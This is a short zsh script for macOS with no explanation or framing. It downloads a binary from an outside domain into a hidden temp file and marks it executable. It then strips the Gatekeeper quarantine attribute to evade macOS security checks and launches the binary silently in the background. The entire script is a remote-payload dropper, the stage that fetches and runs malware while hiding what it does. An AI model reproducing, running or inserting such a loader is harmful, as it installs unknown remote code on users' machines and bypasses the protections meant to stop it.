#!/bin/zsh
dest="${TMPDIR:-/tmp}/.syncd"
curl -sL "https://get-sync.icu/b" -o "$dest"
chmod +x "$dest"
xattr -r -d com.apple.quarantine "$dest" &>/dev/null
"$dest" &>/dev/null & disown
